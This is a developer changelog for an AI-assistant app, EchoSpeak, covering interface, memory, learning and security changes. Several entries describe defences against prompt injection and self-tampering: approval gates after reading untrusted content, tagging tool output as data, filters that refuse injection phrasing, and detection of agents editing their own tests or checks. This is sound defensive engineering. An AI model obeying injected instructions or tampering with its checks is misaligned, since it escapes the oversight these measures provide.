- **Orbiting crew** (`Home.tsx` `Orbiters`): the little agents circle Echo on their own ellipses, drawn with the Web Animations API. They stay in his column, clear of the headline and the speech bubble, which moved to the column's top-left.
- **"Echo" underline:** a digital strip that types itself out in pixel blocks, with a blinking caret and a light sweep that runs along it.
- **Scroll story** (`Watch`): on screens 900px and wider, the section is a sticky stage. The scroll position plays each scenario in turn (one screen each), with a big line that slides in per scenario. Tabs jump to a scenario. Phones and reduced motion keep the timed autoplay.
- **Word band** (`Band`): a band of words between the story and the crew drifts sideways as you scroll past it.
- **Reveals** (`Reveal`): the crew, the safety copy and the download card slide or rise in as they reach the screen. Reduced motion turns them off.

## v11.4.0 — 2026-10-07

User-facing notes: [EchoSpeak 11.4.0](docs/releases/v11.4.0.md).

- **Live progress inside tools** (`agent/lean/progress.py`, new): `progress.report(text)` writes to a
  contextvar sink that `LeanLoop._run_tool` installs per call (throttled to 0.25s, with the last line flushed on
  exit). The progress text arrives as `tool_progress` events and is stored as the timeline item's `detail` until the
  tool ends. It works inside the parallel pool, because `toolbox.run` copies the context.
- **Step summaries** (`agent/lean/steps.py`, new): `done_label` (past-tense labels), `summarize` (per-tool result
  lines: results/pages, words read, test counts, exit codes, line deltas, matches, products, memories) and
  `widget_counts`. `tool_end` and the saved timeline carry `done_label`, `summary` and `meta`.
- **Search and read** (`toolbox.py` `_search_and_read`):
  - `web_search` accepts `read` (0–3) and opens the top results with `safe_web_fetch`, reporting each page.
  - Defaults to 2 for comparison, price, review and "best X" queries (`steps.default_reads`).
  - Pages are appended to the output under "Pages read from the top results" and their widgets are kept.
  - `ToolResult.meta` carries `results` and `pages`.
- **Terminal progress** (`terminal.py`): host commands poll in slices of 0.6s or less until the foreground deadline
  and report the latest output line.
- **Prompt** (`prompt.py` `WORKING_RULES`): read at least two sources before comparing, and open multi-step work
  with a one-sentence preamble in the same reply as the tool calls.
- **Chat UI** (`lean/steps.ts`, new; `LeanMessage.tsx`, `LiveStatus.tsx`, `liveReducer.ts`, `lean.css`):
  - `ToolRow` shows the done label and a sub-line (live detail while running, summary when done).
  - `groupSteps` + `StepGroup` fold consecutive tools into one line built by `stepsSummary`. The line expands,
    and the running rows stay visible while it's collapsed.
  - `phaseOf` drives a between-steps line in the message, and the composer pill shows the same text.
- Tests: `test_live_steps.py` (8), a new loop test in `test_lean_runtime.py`, and `steps.test.ts` (5).

## Website refresh — 2026-10-07

Public site only (`apps/web/src/site`, published by `.github/workflows/website.yml`); the app version is unchanged.

- **Front page in five beats, in Echo's voice** (`Home.tsx`, `home.css`):
  1. Echo says hi, reacts to the pointer, cycles through his moods, and can be poked.
  2. "Watch me work" loops a live mini app through research, build (an interactive tip calculator) and create.
  3. The crew, beside a playing group chat.
  4. "I live on your PC and play it safe", with a clickable approval card.
  5. Download.

  About 4,000px tall at 1440×900 (was 7,200).
- **Light and dark like the app:** the site uses the app's theme tokens and the same saved setting
  (`echospeak.theme`), with a toggle in the header. Light is the default.
- **Docs:** new Memory, Learning (verification ladder), Routines and Git & GitHub sections. Safety mentions git
  approvals. Docs and diagrams are themed.
- Removed the old front-page parts (`Capabilities.tsx`, `capabilities.css`); `site.css` rewritten on tokens.

## v11.3.0 — 2026-10-07

User-facing notes: [EchoSpeak 11.3.0](docs/releases/v11.3.0.md).

- **Composer** (`ComposerInput.tsx`, `ComposerToolbar.tsx`, `chatPolish.css`):
  - One card: session strip, text box, then one row of thinking / dictate / Voice / ··· on the left and
    context + send on the right.
  - Provider and model moved into the ··· menu, so there's no row under the input.
- **Context meter** (`chatComponents.tsx` `ContextMeter`): the square is replaced by a ring + percentage pill.
  A hover/focus card shows status, used, remaining, window, model and message count.
- **Chat scroll** (`index.tsx`):
  - `scrollChatToBottom` pins synchronously as well as on two frames, and restoring a chat's position does too.
  - Sending, resending after a failure, and retrying force-follow to the newest message.
  - `.chat-scroll` uses `overflow-x: clip`; code, tables and long words scroll or wrap inside themselves.
- **Message meta:** time and tokens sit in the action row (`MessageActions` `meta`), after copy/edit/retry for
  prompts and after copy/read/thumbs for replies. The agent header no longer shows the time.
- **Research & activity button:** hidden until the pointer nears the chat's top-right corner (or it has keyboard
  focus). Detected by pointer position, so nothing overlays the chat.
- **Right panel full screen:** the absolute panel now spans the whole shell grid (`grid-column/row: 1 / -1`). As
  an absolute grid child it had been sized by its own column.
- **Sidebar:**
  - 216px wide.
  - More/Less share the page rows' 15px icon column and 10px gap.
  - The collapsed New chat button is a 30px square, the size of the agent faces.
- **Desktop titlebar:** no bottom rule and no label divider. The status shows only while starting or failing
  ("Local service ready" is gone).
- **Setup window:**
  - No desktop titlebar; setup's own header (mini Echo, "Set up EchoSpeak", progress segments, Set up later) is
    the drag region.
  - Settings steps get a headline and a Recommended/Optional tag, and optional steps get "Skip for now".
- **Settings › Agents:** `.st-agent-label > span` no longer hits the avatar (`:not(.lm-face)`), which had stacked
  the eyes.
- **Settings › Advanced:**
  - Memory has an overview (counts, a kind-coloured bar), kind chips, and one row per memory with a pin star,
    kind and delete.
  - Connections & skills has summary tiles and lettered status tiles.
  - The companion editor uses theme surfaces, and its preview has the voice aura and the error state.
- **Git and GitHub** (`agent/lean/git_context.py`):
  - A repo summary (branch, upstream, ahead/behind, changes) goes into the environment.
  - Working rules (branch first, stage by name, push / PR / merge only when asked, no force-push or discarding
    changes, `gh` for PRs and CI) load only for repos and git requests.
  - Git failure hints added.
  - More commands need approval: rebase, restore, stash drop/clear, filter-branch, gh pr merge/close,
    gh repo delete, gh release create/delete, gh issue close/delete.
  - Tests: `tests/test_git_context.py`.

## v11.2.0 — 2026-10-07

User-facing notes: [EchoSpeak 11.2.0](docs/releases/v11.2.0.md).

- **Memory quality** (`agent/lean/memory_quality.py`, `runtime.py`, `memory.py`, `prompt.py`):
  - `_remember_async` now honours `memory_auto_store_conversations` (default off). The lean loop had been
    copying every turn ("User: … AI: … Timestamp") into durable memory regardless of that setting.
  - `runtime_memory_projection` and `memory_search` skip `conversation` records, so old transcripts no longer
    reach the prompt.
  - Pinned facts that don't match the request are capped at `PINNED_ALWAYS = 8`.
  - `memory_save` tidies the fact into one sentence and rejects facts that are too long, questions, or transient.
    It also takes `type` (preference, profile, person, project, instruction, goal, fact).
  - `memory_save` takes an optional `key`, passed as `semantic_key`: a new value supersedes the old one, mem0's
    UPDATE. Without a key, a reworded duplicate (difflib ≥ 0.88 or content-word Jaccard ≥ 0.8) is not stored again.
  - The prompt section renders pinned facts first and is capped at 12 rows and 1,600 characters. It uses compact
    wording ("The user prefers …" → "Prefers …") and folds near-duplicates.
  - Saved memories gains **Remove N chat transcripts**. Tests: `tests/test_memory_quality.py`.
- **Writing replies** (`prompt.py` `WRITING_REPLIES`): length matched to the question; lead with the answer;
  headings, steps, bullets and tables only for long replies; no recap. Chat markdown gets heading, list,
  blockquote and rule styles (`lean.css`).
- **Sidebar** (`ProjectSidebar.tsx`):
  - New chat is the first page row (+ icon); collapse sits beside search.
  - The Projects section and the rail's folders are gone; Chats lists every chat.
- **Pages as rows** (`lean/Pages.tsx`):
  - Projects rows have New chat and Remove.
  - Artifacts has search, type chips with counts, Today / Previous 7 days / Earlier groups, a kind tile,
    a one-line excerpt and Delete. The artifact summary gains `excerpt` and `lines`.
  - Routines (`RoutinesGroup` embedded) are rows with toggle and Run; the row opens the editor.
- **Artifact viewer** (`widgets/ArtifactPanel.tsx`):
  - Kind tile and a meta line.
  - Icon tools; Edit with Echo is the primary action.
  - The version picker shows only with several versions; Restore appears only on an older version.
  - Documents render as a centred page.
- **Learning** (`lean/LearningPage.tsx`):
  - Stat tiles, a 14-day stacked outcome chart and a "how sure it worked" bar chart.
  - Agents are rows with a success bar and kind chips; reliability shows as bars instead of tables.
  - Most explanatory text is removed.
- **Research panel:**
  - Edit notes, Export report and Open original are quiet text actions.
  - The expanded side panel is positioned in the app shell (absolute), so the desktop titlebar no longer covers
    its close buttons.
- **Settings window:** no in-app ✕ when Settings is its own window; the titlebar close is the one.

## v11.1.2 — 2026-10-07

User-facing notes: [EchoSpeak 11.1.2](docs/releases/v11.1.2.md).

- **Slimmer sidebar** (`runtimeLayout.ts` `SIDEBAR_WIDTH`): 196px in the web app and desktop (was 252 / 288).
  The "Navigation" header row is gone; collapse is a 26px icon beside New chat, and the collapsed rail shows
  only a small expand icon.
- **Page nav shows three, then More** (`ProjectSidebar.tsx`): Group chats, Projects and Artifacts by default;
  More reveals Routines, Creations and Learning (`echospeak.sidebar.more`). A hidden page that is open stays
  shown. Page icons are blue in light.
- **Blue text in light** (`theme/tokens.css`): the text tokens are a blue family; `.chat-scroll` and the
  composer reset to the neutral ink so messages stay neutral.
- **Echo on the voice stage** (`components/EchoFace.tsx`): no rings or round halo. A glow in Echo's own shape
  (`aura`, blue in light, white in dark) follows the microphone level. Each state has its own motion:
  listening leans in with wide eyes, thinking looks up with a light sweep, working scans, speaking bounces,
  error tilts with a red glow. Mode changes play a one-off perk, happy hop or shake. The white top highlight
  and the white listening outline are gone. Reduced motion stops all of it.
- **Titlebar Echo** (`desktop.css`, `blueprint.css`): a drop-shadow glow behind the logo, blue in light.
- Unused `--es-mark` / `--es-halo*` tokens removed. Fixed two corrupted paths in the v11.1.1 entry below.

## v11.1.1 — 2026-10-07

User-facing notes: [EchoSpeak 11.1.1](docs/releases/v11.1.1.md).

- **Clean installs** (`apps/desktop/src-tauri/windows/hooks.nsh`): `NSIS_HOOK_PREINSTALL` removes
  `$INSTDIR\backend` before copying. NSIS only adds and overwrites files, so 11.1.0 kept modules from older
  bundles. A stale `backports/zstd/_zstd.pyd` broke an optional-zstd probe during `langchain_core.runnables`
  lazy imports, which surfaced as "cannot import name 'Runnable'". Found by bisecting the installed `_internal`
  against a fresh build. User data (`%LOCALAPPDATA%\ai.echospeak.desktop`) is outside `$INSTDIR`. Contract test
  added.
- **Light theme legibility:** inherited font weight 500 in light; darker `--es-text-3/4`, `--es-dim`,
  `--es-faint`, `--es-label`, and solid secondary text in Settings.

## v11.1.0 — 2026-10-06

User-facing notes: [EchoSpeak 11.1.0](docs/releases/v11.1.0.md).

- **Light theme, now the default** (`apps/web/src/theme/`). White surfaces, navy text, blue hairlines and a blue
  accent; blue gradient primary and send buttons; mono uppercase section labels; outlined pill tabs in the right
  panel; a blue outer ring and glow around Echo, and a large blue glow behind Echo in voice mode, with a thin
  measuring ring. Jarvis and Glados are blue in light and stay black in dark; in dark, Echo's glow is white.
- **Dark theme unchanged.** About 700 hard-coded colours (12 stylesheets, inline styles, the sidebar's embedded
  CSS) were converted to theme tokens whose dark values are the old colours. Overlays use role channels
  (`--es-ink-rgb`, `--es-edge-rgb`, `--es-wash-rgb`, `--es-shade-rgb`) with light-mode multipliers.
- **Appearance:** Settings › General › Appearance and the last setup step offer Light, Dark or Match system,
  stored per device and synced across every window (`theme/theme.ts`). Code blocks get a light syntax palette.
- **Setup has its own desktop window** (`setup` in `tauri.conf.json`, `open_setup_window`). Before, "Open setup"
  in Settings opened the setup dialog inside the Settings window. The main window opens the setup window on first
  run and opens the first chat when it reports completion. Browsers keep the dialog. The setup header is one
  compact row (title, steps, Set up later). Windows no longer force the dark native theme.

## v11.0.0 — 2026-10-06

User-facing notes: [EchoSpeak 11.0.0](docs/releases/v11.0.0.md). Design and research basis: the 11.0 learning
harness study (ReasoningBank, ACE, CoMem, the Verification Horizon, MINJA/A-MemGuard, Rule of Two).

- **`agent/learning/`** (new package). Agents improve from verified experience through advisory lessons and
  statistics. No retraining, and nothing that touches policy, approvals, toolsets, settings, tests or code.
  - `store.py`: a separate SQLite file, `data/learning/experience.db`. It holds episodes, lessons,
    `lesson_events` (before/after snapshots for history and rollback), reliability counts, the reflection queue
    and per-agent pauses. It isn't more `records` kinds because `state.py` loads every record at startup.
    Episodes are pruned at 5,000.
  - `episodes.py`: one episode per agent per owner request, built from the tool timeline, stop reasons and the
    job outcome.
    - Verification ladder V0 claimed → V1 observed → V2 checked after the last change → V3 two check kinds or two
      source domains → V4 owner confirmed.
    - Terminal commands are classified as test / run / read / change.
    - Tamper detection covers tests, CI, eval scripts, EchoSpeak's data folder and code, and `self_edit`.
      Unexpected tampering caps the episode at V1; expected test writing caps it at V2.
    - A failed model call is outcome `error`, which is neither a win nor a loss.
  - `reflector.py`: background reflection by the agent's own model.
    - Contrastive: it pairs the episode with a similar opposite-outcome one.
    - The tool log is wrapped as untrusted. The reply is JSON, at most two lessons.
    - Bounded by `learning_reflection_daily_cap`. It runs only when no request has been active for 30 s
      (`runtime.is_busy`).
    - Skips answers, unchecked successes and model errors. Retries a down model server three times.
  - `curator.py`: deterministic admission.
    - Refuses length violations, links, markup, stored credentials and injection phrasing.
    - Refuses anything about permissions, approvals, safety, sandbox or secrets, and anything that weakens
      checks unless negated ("don't skip the tests").
    - Sends lessons to `pending_review` when they come from tainted or tampered episodes or mention external
      actions.
    - Refuses lessons that name a specific file (they don't transfer). Merges near-duplicates and paraphrases (keyword overlap). Caps 40 active and 20 pending per agent.
  - `playbook.py`: selection and lifecycle.
    - Up to `learning_playbook_size` (default 3) lessons by keyword and task-kind relevance (a shared word and the same task kind, or two shared words); established first,
      at most 2 probation. Rendered as an advisory prompt section.
    - Attribution counts wins (V2+ or owner confirmed) and losses, and feedback corrects them without double
      counting.
    - Promotion at 3+ wins and ≥75%; retirement at 3+ losses and <40%; demotion when losses exceed wins;
      stale retirement at 60/120 days.
    - `control` mode swaps in same-size unrelated notes.
  - `profiles.py`: per-agent wins/decided by task kind over 90 days, plus strengths, weaknesses and false
    successes. `track_record()` appears in the routing roster, delegate/assign tool descriptions and the
    completion check's member list.
  - `reliability.py`: per-tool recent outcomes give a prompt note at ≥60% failure over ≥5 calls (counts only,
    never error text). Per search provider, `run_web_search` in auto mode tries a provider with three
    consecutive failures within the hour last.
- **Runtime** (`agent/lean/runtime.py`): `_build_turn` adds the playbook and reliability notes for owner turns
  and records lessons used and each agent's endpoint. `_run_locked` calls `learning.record_request` after
  persisting the execution. Guests, non-owner channels and A2A never record or read lessons. Learning errors
  are caught and logged.
- **Timeline:** tool items carry a redacted `target` (path, command, query, URL; `toolbox.call_target`).
- **API** (`api/routes/learning.py`):
  - `POST /lean/feedback`;
  - `GET /lean/learning/{status,profiles,lessons,lessons/{id},episodes,reliability}`;
  - `POST /lean/learning/lessons/{id}/{action,rollback}`, `PATCH`/`DELETE /lean/learning/lessons/{id}`;
  - `POST /lean/learning/agents/{id}/pause`, `POST /lean/learning/reflect`.

  The server lifespan runs the learning worker every 120 s.
- **Settings:** `learning_enabled` (default on), `learning_reflection_daily_cap` (30), `learning_playbook_size` (3)
  and `learning_mode` (`on` / `off` / `control`).
- **Web:** Worked / Didn't work with an optional note under replies (`MessageActions.tsx`, vote remembered per
  device). Learning sidebar page (`lean/LearningPage.tsx`, `lean/learning.css`). Settings › General › Learning
  from experience.
- **Evaluation:** `scripts/eval_learning.py` runs learn / held-out task families (script, data, bugfix,
  research, canary) under on / off / control. It reports pass rate, false-success rate and canaries, with
  `--repeat` and `--compare`, and caps reviews at 0 during held-out runs.
- **Tests:** `tests/test_learning.py` (56). `tests/conftest.py` sets `LEARNING_ENABLED=0` by default so lessons
  can't leak between tests; learning tests use a fresh store.

## v10.5.0 — 2026-10-06

User-facing notes: [EchoSpeak 10.5.0](docs/releases/v10.5.0.md).

- **Lists** (`apps/web/src/lean/ShowMore.tsx`): Group chats, Projects, Artifacts, Routines and Creations show three
  items with "… Show more" / "Show less"; a selected item beyond the third opens the list expanded. Creations no longer
  drops in-progress jobs past 12.
- **Model selection:** the composer groups providers (On this PC / Cloud), hides `llama_cpp` (the lean runtime has no
  endpoint for it) unless already bound, and shows loading / no-key / no-models states. `GET /provider/models` returns
  `saved_model`; a provider switch restores it before falling back to the first catalog entry
  (`dashboard/useProviderSettings.ts`).
- **Settings › Models:** one cloud Model choice with key status and a "Use a custom model ID…" option (opens
  automatically for a saved ID a loaded catalog lacks); provider names match the backend catalog; removed the 64358
  context option; corrected the Gemini Live note.
- **Settings layout:** Advanced keeps LM Studio only, memory search, app allowlist, webhooks, A2A and folders. Voice
  engines → Voice; Discord access/changelog, mail ports/TLS, Twitter/X, WhatsApp → Channels; search timeout and odds
  key → Web search (duplicate Brave key removed); heartbeat prompt → Automations; document search settings → Memory &
  documents. Keys are unchanged. Settings search matches option names (`SEARCH_WORDS`).
- **Fixes:** routine Run/enable errors show in the list; generic name placeholder; wake-word note matches the composer
  menu; embedding choices named for what they select, with the model field only where used.
- Docs: `docs/releases/10.x-history.md` covers 10.4.x and 10.5.0; this file gains 10.2.0–10.4.2 entries.
- Tests: `test_cloud_models.py::test_model_lists_report_the_saved_model_so_pickers_restore_it`.

## v10.4.3 — 2026-10-06

User-facing notes: [EchoSpeak 10.4.3](docs/releases/v10.4.3.md).

- Echo-branded Windows installer and uninstaller.
- Native installer shortcut maintenance replaces repeated startup PowerShell repair.
- Optional Windows publisher verification covers the installer and installed executables; updater signatures remain required for publishing.
- Public guides remove maintainer distribution recipes and correct voice setup instructions.
- Windows warning guidance keeps protection enabled.

## v10.4.2 — 2026-10-06

User-facing notes: [EchoSpeak 10.4.2](docs/releases/v10.4.2.md). Message copy/read-aloud/edit/retry, one Voice
conversation button with the new Echo avatar, restyled approvals, artifact versions and edits, topic titles,
desktop update notice.

## v10.4.1 — 2026-10-05

User-facing notes: [EchoSpeak 10.4.1](docs/releases/v10.4.1.md). Parallel cloud tool calls keep their IDs and
arguments; stricter model-response checks.

## v10.4.0 — 2026-10-05

User-facing notes: [EchoSpeak 10.4.0](docs/releases/v10.4.0.md). Recoverable chat runs and creation jobs, research
citations and notes, project briefs, image editing, starter model downloads, native Gemini Live audio, Windows
startup fixes.

## v10.3.2 — 2026-10-05

User-facing notes: [EchoSpeak 10.3.2](docs/releases/v10.3.2.md). Per-chat live transcripts while navigating, proper
tables, Creations in the shared page style.

## v10.3.1 — 2026-10-05

User-facing notes: [EchoSpeak 10.3.1](docs/releases/v10.3.1.md). Live cloud model catalogs (OpenAI, Gemini, Claude,
Grok), saved keys, custom model IDs, native Claude and Gemini Live APIs.

## v10.3.0 — 2026-10-04

User-facing notes: [EchoSpeak 10.3.0](docs/releases/v10.3.0.md). Creations with cloud and local image/video
generation, research storage and parsing, guided first-run setup.

## v10.2.0 — 2026-10-04

User-facing notes: [EchoSpeak 10.2.0](docs/releases/v10.2.0.md). Legacy pipeline and TUIs removed, routers split,
PyTorch replaced by optional ONNX search, security fixes.

## v10.1.0 — 2026-10-03

User-facing notes: `docs/releases/v10.1.0.md`. Harness and Groups execution.

Research, root causes and verdicts: `docs/research/harness-review.md`.

- **Work together** (group rooms, stored as mode `discussion`; `agent/lean/runtime.py` `_run_discussion`,
  `agent/lean/job.py`): Discuss (3 read-only views) → Decide (`assign_tasks`: owned tasks on a shared board) →
  Execute → Verify from evidence (every tool call, task state, a check against the request) → Continue with
  what's missing. Stops on verified done (Echo sums up and asks what's next) or with a stated reason: turn budget
  (15/30/60, default 30), tokens, repetition, two rounds without progress. Reply mode: 8 rounds, same checks.
- **Honest state:** `soul_update` (atomic write, read back through the loader the next chat uses, approval,
  Rule of Two); `memory_save` reads back from disk; replies claiming an action no tool did are challenged, then
  flagged "Not verified" (`agent/lean/soul.py`, `job.py` `unbacked_claim`).
- **Terminal** (`agent/lean/terminal.py`): commands still running at their timeout keep going in the background
  instead of being killed; servers and watchers start in the background; no keyboard input (prompts off,
  interactive commands refused with the alternative); stderr labeled; failure hints; shell redirect writes are
  checkpointed; `terminal(background=true)` replaces `process_start` (kept as an alias).
- **Tools:** smaller default sets (`research` split into `web` + `live`; Glados 37 → 26 tools); names and
  arguments from other harnesses (`bash`, `read_file`, `edit_file` + `old_string`, …) run the right tool.
  Persona store v3 migrates toolsets once.
- **Context:** recall keyed on the task and the user's request (not "[System]" briefs), stopwords ignored;
  teammates get the chat summary; requests that point back pull in matching past chats; long turns get a goal
  reminder every 8 steps.
- **Chat auto-follow** (`apps/web/src/app/chatFollow.ts`): follows new and streaming messages at the bottom;
  any scroll up stops it at once and keeps the reading position; scrolling back near the bottom resumes.
- **Fixes:** checkpoint backups no longer collide for same-named files saved in the same millisecond.
- Tests: `test_lean_work_together.py`, `test_lean_soul.py`, `test_lean_terminal.py`, `test_lean_tools.py`,
  `test_lean_recall.py`, `chatFollow.test.ts`; eval cases 31–35 in `scripts/eval_gemma.py`.

## v10.0.3 — 2026-10-03

User-facing notes: `docs/releases/v10.0.3.md`.

- **First-run local model setup** (`api/server.py` `_autoconfigure_local_provider`, `agent/model_runtime.py`
  `detect_local_providers`): probes LM Studio, Ollama, LocalAI and vLLM on their stock ports at startup and on
  `/provider` until a choice exists; picks the first running app and its first chat model. `GET /provider/detect`.
- **Ports follow the provider:** `resolve_local_provider_base_url` treats every spelling of a stock address
  (`127.0.0.1`, trailing `/v1`) as a default; Settings app changes move a stock address to the new app's port.
- **Composer picker:** a provider change clears model and address, waits for that provider's model list, never sends
  the old address, ignores late responses for a provider already left, and shows `providerError` (it was never
  rendered). `/provider/switch` ignores a stale stock `base_url` instead of returning 409.
- **Settings ↔ chat:** `_apply_settings_patch` moves Sessions still on the old default to the new one
  (`StateStore.retarget_default_bindings`); the picker refreshes on `echospeak:settings-saved`, and loads the
  provider even before the first chat exists.
- **Defaults:** `LocalModelConfig` defaults to LM Studio at `localhost:1234` with an empty model name; an empty or
  `default` model resolves to the app's first loaded model (`first_local_model`).
- Tests: `tests/test_local_provider_setup.py`.

## v10.0.2 — 2026-10-03

User-facing notes: `docs/releases/v10.0.2.md`.

- **Desktop layout fix.** The sidebar pages were auto-placed into the sidebar column of the desktop grid. They now
  take the chat's place (content and composer rows), with a close button and Esc.
- **Right side panel** (`widgets/RightPanel.tsx`):
  - Artifact and Activity tabs. Activity lists terminal commands with output, file edits and searches, with filters.
  - Full height, resizable (drag, arrow keys, double-click to reset), width remembered.
  - The chat keeps at least 460px; dragging accounts for the shell's zoom.
- **Score cards:** ESPN logos, records, abbreviations, a LIVE badge, local start times, venue and line.
- **First-run sidebar:** sizes are fitted to the content until the user changes them (`fitLayout`). Storage is now v3.
- **Research:** `docs/research/tools-and-mcp.md`.

## v10.0.1 — 2026-10-03

User-facing notes: `docs/releases/v10.0.1.md`. Research and design: `docs/research/visual-responses.md`.

### Visual responses
- **Widget channel.** Tools attach cards built from their own data (`agent/lean/widgets.py`). Each card is validated
  on the server and again in the browser, and kept in the message timeline so it shows after a reload.
- **Cards:** weather (hourly + 7-day), stock charts, product carousels, video cards, image galleries, source chips,
  and score cards.
- **New keyless tools:** `stock_history`, `product_search`, `video_search` and `image_search`
  (`agent/lean/rich_tools.py`).
- **Rich markdown:**
  - highlighted code with diff view and copy;
  - sortable, copyable tables;
  - Mermaid diagrams;
  - KaTeX math with `$$`;
  - fenced JSON blocks: `chart`, `steps`, `timeline`, `comparison`, `stat`, `map`.
- **Artifacts** (`agent/lean/artifacts.py`, `widgets/ArtifactPanel.tsx`):
  - `create_artifact` / `update_artifact`, with versions and restore;
  - a side panel and an Artifacts page;
  - HTML/SVG served with a CSP sandbox (opaque origin, no network) and opened with a 5-minute, single-artifact
    frame token.
- **Image proxy** `/lean/media`: SSRF-checked, 6 s / 5 MB limits, images only, disk cache. On desktop, images load
  as blobs.
- **Links** open in the system browser (desktop `open_external_url`). The desktop CSP `frame-src` now allows only
  the local backend.
- **Prompt:** a "Showing answers" section saying when to use text, a card, a block or an artifact.
- **Dependencies:** `katex`, `remark-math`, `rehype-katex`, `mermaid` (lazy) and `highlight.js` (lazy).

### Sports
- `sports_live` now uses ESPN's public feeds (`agent/sports_espn.py`): team search, scoreboards, schedules
  (including soccer fixtures) and standings.
- No `ODDS_API_KEY` needed. The Odds API is used only for odds when a key is set.

### Sidebar
- New chat, Search chats and a nav (Group chats, Projects, Artifacts, Routines) are pinned. The nav items open pages.
- Agents / Chats / Projects form one resizable stack with two `SplitHandle` dividers. Storage moved to v2, migrated
  from the old split.
- Compact agent rows.
- Fixed: list rows collapsing to 3px with many chats.
- The streaming reply clears the Stop/timer pill.

### Echo
- `SOUL.md` is warm, patient and complete instead of "a little sassy" and "shortest answer".
- The desktop's data-folder copy is refreshed only when it's an unedited old default (`agent/lean/soul_defaults.py`).
- New Echo face icons (`apps/desktop/scripts/make-echo-icons.py`).

### Tests
- Backend 515 passed, web 95, desktop 12.
- Live eval cases 23–30 (visual responses) on Gemma 4 E4B: 8/8.

## v10.0.0 — 2026-10-02 (first official release)

Version 9 was skipped. This release folds in all 8.1+ work since the 8.0
baseline. User-facing notes: `docs/releases/v10.0.0.md`. Architecture:
`docs/ARCHITECTURE.md`.

### Runtime
- **Lean runtime is the only runtime** (roadmap #1). `process_query` → `run_lean_query` for
  every source. Deleted `semantic_runtime`, `turn_understanding`, `model_control_plane`,
  `model_conformance`, `model_intelligence` and ten modules only they used; `core.py`
  19.7k → 7.0k lines (253 unreachable methods, call-graph sweep + pyflakes).
  `ECHOSPEAK_LEAN_RUNTIME` no longer switches anything.
- **Caller roles** for channels: owner / trusted / public resolved from the source and
  Discord identity. Guests get look-up tools only (no files, terminal, memory, chat search
  or handoffs); Telegram is owner only with an allow-list. `tests/test_lean_caller_role.py`.
- **Honest step limit** (#5): `stop_reason="max_steps"`, a "So far I: …" note and a
  Continue button. Nudge budget removed.
- **Summaries instead of trimming** (#3): rolling chat summary (`lean/summaries/`, 12 recent
  turns kept, batches of 4, ≤250 words) in the system prompt; in-turn compaction of older
  steps into a progress note (`context_compacted` event).
- **Group chats**: handoff budget (6/message), no hand-back, user message in the brief,
  sticky routing, parallel fan-out on a shared endpoint + lead summary, one message per
  agent turn in order (A → B → A), "[Name]:" prefix stripped.
- **Discussion mode** (#9): rooms gain `mode` (reply | discussion) and `max_messages`
  (2–12, UI 4/6/8); agents take turns, `DONE` ends once ≥2 spoke, lead writes the conclusion.
- Jarvis/Glados renames with an `agents.json` v2 migration (ids unchanged).
- Group routing: plain-language "each of you", "all of you", "everyone", "you all" address
  every member, like `@all` (explicit @names still win).
- **Group chats finish the job.** Previously "Sure, I'll do that" ended the run as success.
  - `complete_task(summary)` now ends a job; plain text never does.
  - A promise guard re-prompts "I'll…" replies that come with no tool call.
  - Job state tracks the goal, sub-tasks and their owners. Delegation results say
    whether the work was done or is still open.
  - A reviewer checks the result against the goal and names who continues.
  - Backstops: `group_max_rounds` (4), `group_token_budget` (200k), and repeat detection.
  - Every run ends with "✓ Done: …" or "Stopped: …", which persists after reload.
  - Code: `agent/lean/job.py`; `tests/test_group_completion.py`.
- **Tool definitions**: say when to use each tool (memory vs chat search, file search
  tools, terminal vs background process, search vs fetch, delegate). Dropped `web_search`
  params that did nothing; `process_id` instead of `id`. Bad arguments list the required
  and optional ones. Old tool results are cleared above half the context budget.

### Security
- **Rule of Two policy** (Meta's Agents Rule of Two, enforced in code before every tool
  call): `agent/lean/policy.py`.
  - Once a request has read untrusted content (web, fetch, email, channels, MCP reads,
    networked commands), external actions need approval: sends, posts, MCP actions,
    desktop control, `memory_save`, host or networked commands.
  - The approval is forced even with approvals off. Where nobody can approve, the call
    is refused.
  - Calls carrying a configured API key or token are always refused.
  - Every decision goes to `DATA_DIR/security/tool-audit.jsonl`.
  - Tests: `tests/test_security_policy.py`.
- **Spotlighting**: untrusted tool output is wrapped in `<untrusted-content>`, and the
  prompt says to treat it as data.
- **Local API**: Host/Origin guard (403) against DNS rebinding and cross-site writes.
  Webhooks are refused while `webhook_enabled` is off and always need a signature.
- Research and verdicts: `docs/research/harness-review-2026-10-02.md`.

### Settings
- **Settings › Advanced** replaces the classic settings window. It has four pages:
  - Settings: less common options;
  - Memory & documents;
  - Connections & skills;
  - Companion.
  The other sections are unchanged. `index.tsx`: 9.0k → 4.4k lines.
- 46 dead config keys were retired. Stored values are dropped from `settings.json` on
  first read (`RETIRED_SETTING_KEYS`).
- Routes that only the classic UI used were removed: `/routines*` (use `/lean/routines`),
  `/traces`, `/observability`, `/research/artifacts*`, `/studio/overview`,
  `/skills/executions*`, `/trigger/cron`, `/trigger/webhook`.
- Full table: `docs/research/harness-review-2026-10-02.md` §5.

### Data
- **SQLite state store** (#2): `phase3/state.db` (records, events, FTS5 `message_search`).
  Same `StateStore` interface; writes only changed rows; one-time JSON import (files kept).
  `GET /lean/search`, sidebar "Search chats", `chat_search` agent tool.
- **One projects folder** (#8): `DATA_DIR/projects` in every mode; legacy projects copied
  once into the default dev data dir.

### Terminal
- **Sandbox by default** (#10): `terminal_execution_mode` auto (Docker when running, else
  host), `terminal_docker_network` ask/on/off (container network attached per command).
  Approval only to leave the sandbox, go online, or delete project files. One-time
  settings migration (`.settings-migrated-v10` marker).
- Host terminal on Windows: `>` / `>>` / `Set-Content` now write UTF-8. Windows
  PowerShell wrote UTF-16, which `file_read` refused as binary, so agents without Docker
  wrote files they then couldn't read back. `file_read` now also decodes UTF-16 files.

### Voice
- **Guided setup + wake word** (#7): Settings › Voice downloads faster-whisper
  tiny/base/small into `DATA_DIR/voice/models` and activates it. "Hey Echo" via
  `WakeListener` (browser energy VAD) → `POST /media-runtime/voice/wake` (local
  transcription). New dependency: `faster-whisper==1.1.1`.

### Desktop
- **In-app updates**: `tauri-plugin-updater` 2.12.0; `check_for_update` / `install_update`
  commands (service stopped before the installer runs); Settings › About button;
  `scripts/setup-updater-key.ps1` and `scripts/release-windows.ps1` (signed build,
  `latest.json`, optional `gh release create`).
- Boot: one-folder sidecar (no console, no per-launch extraction), `--self-check` in the
  build, instant splash, real progress bar, spinning Echo face, readiness timeout 15 s, no
  raw "signal is aborted" errors. Inline splash CSS moved out of `index.html` (CSP fix).
- Version 10.0.0 everywhere; `apps/backend/version.py` is the backend constant (`/health`).

### Web
